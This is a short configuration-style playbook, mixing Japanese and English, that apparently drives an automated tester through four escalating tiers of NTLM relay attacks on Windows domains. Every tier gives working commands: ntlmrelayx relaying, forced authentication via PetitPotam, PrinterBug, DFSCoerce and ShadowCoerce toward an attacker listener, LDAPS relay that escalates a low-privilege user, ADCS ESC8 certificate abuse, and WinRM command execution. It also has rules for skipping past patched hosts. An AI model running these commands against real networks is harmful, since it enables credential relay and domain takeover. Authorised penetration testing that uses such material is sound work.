---
type: smb_signing
max_iterations: 4
---

# SMB Signing / NTLM Relay Refinement Strategy

oracle が `inconclusive` を返した場合の進化経路。

## Tier 1: Canonical scan + opportunistic relay

```
nmap --script smb2-security-mode -p 445 <targets>
ntlmrelayx.py -tf relay_targets.txt -smb2support --no-smb-server
# coercion 待機 (passive listener)
```

**成功条件**: signal-a + signal-b 両方 true。
**次 tier トリガー**: signing not_required だが認証が降ってこない (coercion 必要)。

## Tier 2: Active coercion via PetitPotam (MS-EFSRPC)

```
coercer coerce -u <low_priv> -p <pwd> -d <domain> \
  -l <attacker_listener_ip> -t <victim_dc> -m petitpotam
```

**成功条件**: NTLM 認証が listener に到達 → relay 試行。
**次 tier トリガー**: PetitPotam がパッチ済み (KB5005413+) で 5808 フィルタ。

## Tier 3: Alternative coercion (PrinterBug / DFSCoerce / MS-FSRVP)

```
coercer coerce -m printerbug   # MS-RPRN, often unfiltered
coercer coerce -m dfscoerce    # MS-DFSNM
coercer coerce -m shadowcoerce # MS-FSRVP (CVE-2022-30154)
```

**成功条件**: 上記いずれかで認証が listener に到達。
**次 tier トリガー**: coercion 全て失敗 → 認証強制経路なし。

## Tier 4: Cross-protocol relay (LDAP / HTTP / WinRM)

```
# LDAPS への relay (signing 強制でも channel binding 弱い場合)
ntlmrelayx.py -t ldaps://<dc> --escalate-user <low_priv>
# HTTP (ADCS Web Enrollment, ESC8)
ntlmrelayx.py -t http://<adcs_host>/certsrv/certfnsh.asp --adcs --template DomainController
# WinRM
ntlmrelayx.py -t http://<host>:5985/wsman -c "whoami"
```

**成功条件**: 別プロトコルへの relay で post action 成功。
**尽きたら**: refuted_with_all_tiers (環境的に relay 不可)。

## Tier Priority Rules

- **signal-i1 scan_only** → Tier 2 (active coercion へ)
- **signal-i2 coercion_failed** → Tier 3 (別 coercion 経路)
- **PetitPotam patched detection** → Tier 3 へ skip
- **SMB signing required** + LDAP signing 弱 → Tier 4 (LDAPS) へ skip
- **ADCS Web Enrollment 検出** → Tier 4 (ESC8) へ skip
